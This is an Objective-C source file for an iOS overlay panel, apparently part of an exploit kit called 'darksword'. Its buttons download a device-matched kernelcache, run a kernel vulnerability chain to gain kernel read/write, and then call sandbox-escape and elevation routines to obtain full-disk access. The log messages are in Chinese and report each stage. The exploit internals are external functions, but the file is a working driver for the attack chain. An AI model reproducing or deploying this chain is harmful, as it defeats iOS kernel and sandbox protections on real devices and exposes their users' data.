#import "DSWPanel.h"
#import <objc/runtime.h>
#include <string.h>

extern bool ds_is_ready(void);
extern bool ds_is_sandbox_escaped(void);
extern uint64_t ds_get_our_proc(void);
extern int  ds_run(void);
typedef void (*ds_log_cb)(const char *msg);
extern void ds_set_log_callback(ds_log_cb cb);
extern void ds_set_progress_callback(void (*cb)(double));
extern void sbx_setlogcallback(void (*cb)(const char *msg));
extern int  sbx_elevate(void);
extern bool ds_is_sandbox_escaped(void);
extern void offsets_init(void);
extern bool dlkcache(void);
extern int  sbx_escape(uint64_t self_proc);
extern int  vfs_init(void);

static NSString *dsw_docs(void) {
    NSString *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return d;
}
static BOOL dsw_haveKernelcache(void) {
    NSString *p = [dsw_docs() stringByAppendingPathComponent:@"kernelcache"];
    return p && [[NSFileManager defaultManager] fileExistsAtPath:p];
}

static void dswlog(NSString *fmt, ...);

@interface DSWPanelVC : UIViewController
@property (nonatomic, strong) UILabel *status;
@property (nonatomic, strong) UITextView *logView;
@property (nonatomic, strong) UIButton *fetchBtn;
@property (nonatomic, strong) UIButton *runBtn;
@end

static DSWPanelVC *gVC = nil;
static UIWindow *gWindow = nil;
static NSMutableString *gLog = nil;
static BOOL gBusy = NO, gDone = NO;

static void dswlog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[dsw] %@", s);
    dispatch_async(dispatch_get_main_queue(), ^{
        if (!gLog) gLog = [NSMutableString string];
        [gLog appendFormat:@"%@\n", s];
        if (gLog.length > 6000) [gLog deleteCharactersInRange:NSMakeRange(0, gLog.length - 6000)];
        gVC.logView.text = gLog;
        if (gVC.logView.text.length)
            [gVC.logView scrollRangeToVisible:NSMakeRange(gVC.logView.text.length - 1, 1)];
    });
}

@implementation DSWPanelVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];

    UILabel *title = [UILabel new];
    title.text = @"内核权限（沙盒逃逸）";
    title.font = [UIFont boldSystemFontOfSize:20];
    title.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:title];

    self.status = [UILabel new];
    self.status.numberOfLines = 0;
    self.status.font = [UIFont systemFontOfSize:13];
    self.status.textColor = [UIColor secondaryLabelColor];
    self.status.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:self.status];

    self.fetchBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.fetchBtn setTitle:@"1. 获取内核缓存" forState:UIControlStateNormal];
    [self.fetchBtn addTarget:self action:@selector(fetch) forControlEvents:UIControlEventTouchUpInside];
    self.fetchBtn.translatesAutoresizingMaskIntoConstraints = NO;
    self.fetchBtn.layer.borderWidth = 1;
    self.fetchBtn.layer.cornerRadius = 10;
    self.fetchBtn.layer.borderColor = UIColor.systemGray4Color.CGColor;
    [self.view addSubview:self.fetchBtn];

    self.runBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.runBtn setTitle:@"2. 运行利用链" forState:UIControlStateNormal];
    [self.runBtn addTarget:self action:@selector(run) forControlEvents:UIControlEventTouchUpInside];
    self.runBtn.translatesAutoresizingMaskIntoConstraints = NO;
    self.runBtn.layer.borderWidth = 1;
    self.runBtn.layer.cornerRadius = 10;
    self.runBtn.layer.borderColor = UIColor.systemGray4Color.CGColor;
    [self.view addSubview:self.runBtn];

    self.logView = [UITextView new];
    self.logView.editable = NO;
    self.logView.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    self.logView.backgroundColor = [UIColor secondarySystemBackgroundColor];
    self.logView.layer.cornerRadius = 8;
    self.logView.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:self.logView];

    UIButton *close = [UIButton buttonWithType:UIButtonTypeSystem];
    [close setTitle:@"关闭" forState:UIControlStateNormal];
    [close addTarget:self action:@selector(closeTap) forControlEvents:UIControlEventTouchUpInside];
    close.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:close];

    UILayoutGuide *g = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [title.topAnchor constraintEqualToAnchor:g.topAnchor constant:16],
        [title.leadingAnchor constraintEqualToAnchor:g.leadingAnchor constant:16],
        [self.status.topAnchor constraintEqualToAnchor:title.bottomAnchor constant:8],
        [self.status.leadingAnchor constraintEqualToAnchor:g.leadingAnchor constant:16],
        [self.status.trailingAnchor constraintEqualToAnchor:g.trailingAnchor constant:-16],
        [self.fetchBtn.topAnchor constraintEqualToAnchor:self.status.bottomAnchor constant:12],
        [self.fetchBtn.leadingAnchor constraintEqualToAnchor:g.leadingAnchor constant:16],
        [self.fetchBtn.heightAnchor constraintEqualToConstant:44],
        [self.runBtn.topAnchor constraintEqualToAnchor:self.fetchBtn.topAnchor],
        [self.runBtn.leadingAnchor constraintEqualToAnchor:self.fetchBtn.trailingAnchor constant:8],
        [self.runBtn.trailingAnchor constraintEqualToAnchor:g.trailingAnchor constant:-16],
        [self.runBtn.widthAnchor constraintEqualToAnchor:self.fetchBtn.widthAnchor],
        [self.runBtn.heightAnchor constraintEqualToConstant:44],
        [self.logView.topAnchor constraintEqualToAnchor:self.fetchBtn.bottomAnchor constant:12],
        [self.logView.leadingAnchor constraintEqualToAnchor:g.leadingAnchor constant:16],
        [self.logView.trailingAnchor constraintEqualToAnchor:g.trailingAnchor constant:-16],
        [self.logView.bottomAnchor constraintEqualToAnchor:close.topAnchor constant:-8],
        [close.bottomAnchor constraintEqualToAnchor:g.bottomAnchor constant:-8],
        [close.centerXAnchor constraintEqualToAnchor:g.centerXAnchor],
    ]];
    [self refresh];
}

- (void)refresh {
    BOOL kc = dsw_haveKernelcache();
    BOOL ready = ds_is_ready();
    BOOL esc = ds_is_sandbox_escaped();
    self.status.text = [NSString stringWithFormat:
        @"内核缓存：%@    内核读写：%@    沙盒逃逸：%@",
        kc ? @"已就绪" : @"未下载", ready ? @"已建立" : @"未运行", esc ? @"已完成" : @"未完成"];
    self.fetchBtn.enabled = !gBusy && !kc && !ready;
    self.runBtn.enabled = !gBusy && kc && !esc;
    self.fetchBtn.alpha = self.fetchBtn.enabled ? 1.0 : 0.4;
    self.runBtn.alpha = self.runBtn.enabled ? 1.0 : 0.4;
}

- (void)fetch {
    if (gBusy) return;
    gBusy = YES; [self refresh];
    dswlog(@"[*] 开始下载内核缓存（型号 + 版本自动匹配）…");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        BOOL ok = dlkcache();
        dispatch_async(dispatch_get_main_queue(), ^{
            gBusy = NO;
            dswlog(ok ? @"[*] 内核缓存已就绪" : @"[!] 内核缓存下载失败，利用链不会运行");
            [self refresh];
        });
    });
}

- (void)run {
    if (gBusy) return;
    // 没有内核缓存就不跑：偏移全 0 会让内核读空地址，直接 panic
    if (!dsw_haveKernelcache()) {
        dswlog(@"[!] 没有内核缓存，拒绝运行利用链（会 panic）");
        return;
    }
    gBusy = YES; [self refresh];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        // 把链和沙盒层的日志全部接进面板
        ds_set_log_callback(^(const char *m) { if (m) dswlog(@"(ds) %s", m); });
        sbx_setlogcallback(^(const char *m) { if (m) dswlog(@"(sbx) %s", m); });

        dswlog(@"[*] 初始化偏移…");
        offsets_init();
        dswlog(@"[*] 运行内核漏洞链…");
        int r = ds_run();
        if (r != 0) {
            dswlog(@"[!] 利用失败（返回 %d）", r);
            dispatch_async(dispatch_get_main_queue(), ^{ gBusy = NO; [self refresh]; });
            return;
        }
        dswlog(@"[*] 内核读写已建立（ds_run=%d），开始沙盒逃逸…", r);
        uint64_t p = ds_get_our_proc();
        dswlog(@"[*] our_proc = 0x%llx", p);
        int escRC = -1;
        if (p) {
            @try { escRC = sbx_escape(p); } @catch (NSException *e) { dswlog(@"[!] sbx_escape 抛异常: %@", e.reason); }
            dswlog(@"[*] sbx_escape 返回 %d，escaped=%d", escRC, (int)ds_is_sandbox_escaped());
            if (escRC != 0 || !ds_is_sandbox_escaped()) {
                dswlog(@"[*] 改用 sbx_elevate() 再试一次…");
                @try { int r2 = sbx_elevate(); dswlog(@"[*] sbx_elevate 返回 %d", r2); }
                @catch (NSException *e) { dswlog(@"[!] sbx_elevate 抛异常: %@", e.reason); }
            }
        }
        dswlog(@"[*] vfs_init…");
        @try { int v = vfs_init(); dswlog(@"[*] vfs_init 返回 %d", v); }
        @catch (NSException *e) { dswlog(@"[!] vfs_init 抛异常: %@", e.reason); }
        BOOL esc = ds_is_sandbox_escaped();
        dswlog(esc ? @"[*] 全盘沙盒权限已获得" : @"[!] 沙盒逃逸未确认成功");
        dispatch_async(dispatch_get_main_queue(), ^{
            gBusy = NO; gDone = YES; [self refresh];
            if (esc) {
                [UIView animateWithDuration:0.25 animations:^{ gWindow.alpha = 0; } completion:^(BOOL f) {
                    gWindow.hidden = YES;
                }];
            }
        });
    });
}

- (void)closeTap {
    [UIView animateWithDuration:0.2 animations:^{ gWindow.alpha = 0; } completion:^(BOOL f) { gWindow.hidden = YES; }];
}
@end

@implementation DSWPanel
+ (instancetype)shared { static DSWPanel *s; static dispatch_once_t o; dispatch_once(&o, ^{ s = [DSWPanel new]; }); return s; }
- (BOOL)showIfNeeded {
    if (![NSThread isMainThread]) { dispatch_async(dispatch_get_main_queue(), ^{ [self showIfNeeded]; }); return YES; }
    {
        if (gWindow) return YES;
        UIWindowScene *scene = nil;
        for (UIScene *s in UIApplication.sharedApplication.connectedScenes)
            if ([s isKindOfClass:UIWindowScene.class]) { scene = (UIWindowScene *)s; break; }
        if (!scene) { dswlog(@"[!] 还没有可用的窗口场景，稍后重试"); return NO; }
        gWindow = [[UIWindow alloc] initWithWindowScene:scene];
        gWindow.windowLevel = UIWindowLevelAlert + 100;
        gVC = [DSWPanelVC new];
        gWindow.rootViewController = gVC;
        gWindow.backgroundColor = UIColor.systemBackgroundColor;
        [gWindow makeKeyAndVisible];
        dswlog(@"[*] darksword 插件已注入");
        if (!dsw_haveKernelcache()) dswlog(@"[*] 没有内核缓存：先点「获取内核缓存」");
        if (ds_is_sandbox_escaped()) dswlog(@"[*] 沙盒已经逃逸过，可直接使用");
    }
    return YES;
}
@end
